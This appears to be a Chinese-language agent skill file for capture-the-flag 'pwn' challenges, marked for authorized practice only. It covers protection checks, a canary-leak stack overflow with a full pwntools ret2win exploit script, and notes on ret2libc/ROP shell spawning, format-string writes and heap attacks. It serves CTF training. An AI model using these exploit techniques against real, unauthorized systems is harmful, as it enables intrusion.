---
name: pwn
description: PWN 打法 —— 保护判断、canary 泄露、栈溢出与 ret2win/ROP、格式化字符串、pwntools 远程利用。
license: 仅限授权练习
metadata:
  author: cf-orchestrator
  version: "1.0"
---

# PWN 打法

## 一、保护机制

```bash
python -c "from pwn import *; e=ELF('challenge'); print(e.checksec())"
```

或手工：PIE（ELF type DYN + 载入基址）、Canary（`fs:0x28`）、NX（GNU_STACK 无 E）、RELRO（`BIND_NOW`）。

## 二、常见题型

### 越界回显 + 栈溢出（canary）

- `read(0, buf, 0x20)` 写；`write(1, buf, 0x40)` 越界回显 → 泄露 canary；再 `read(0, buf, 0x100)` 溢出。
- 偏移：canary 通常 `buf+0x28`（即 40），saved rbp `+0x30`，saved rip `+0x38`。
- 有 `win()` 就 ret2win；PIE 关闭时地址固定。

```python
from pwn import *
p = remote(host, port)
p.recvuntil("写下第一行便签: ")
p.send(b"A\n")
p.recvuntil("你的便签是: ")
leak = p.recvn(0x40)
canary = u64(leak[0x28:0x30])
payload = b"A"*0x28 + p64(canary) + b"B"*8 + p64(WIN)
p.send(payload)
print(p.recvall(timeout=5))
```

### ret2libc / ROP

- 泄露 libc 地址（puts/read 的 GOT）→ 算 libc base → `system("/bin/sh")` 或 open/read/write。
- 注意 64 位栈对齐：多放一个 `ret` gadget。
- `ROPgadget` / pwntools `ROP(e)`。

### 格式化字符串

- `%p` 找偏移，`%n` 写；先 `AAAA.%p.%p...` 定位参数位置。

### 堆

- UAF / double free / tcache poisoning；按 libc 版本查偏移。

## 三、远程

- 直接 `remote(host, port)`，不要本地跑（无 WSL）。
- 交互慢就加 `sleep` / `recvuntil` 明确锚点。

## 四、输出

- `work/exp.py` 可复现。
- `FLAG: flag{...}` + 保护机制 + 偏移 + 泄露值 + exp 关键片段。
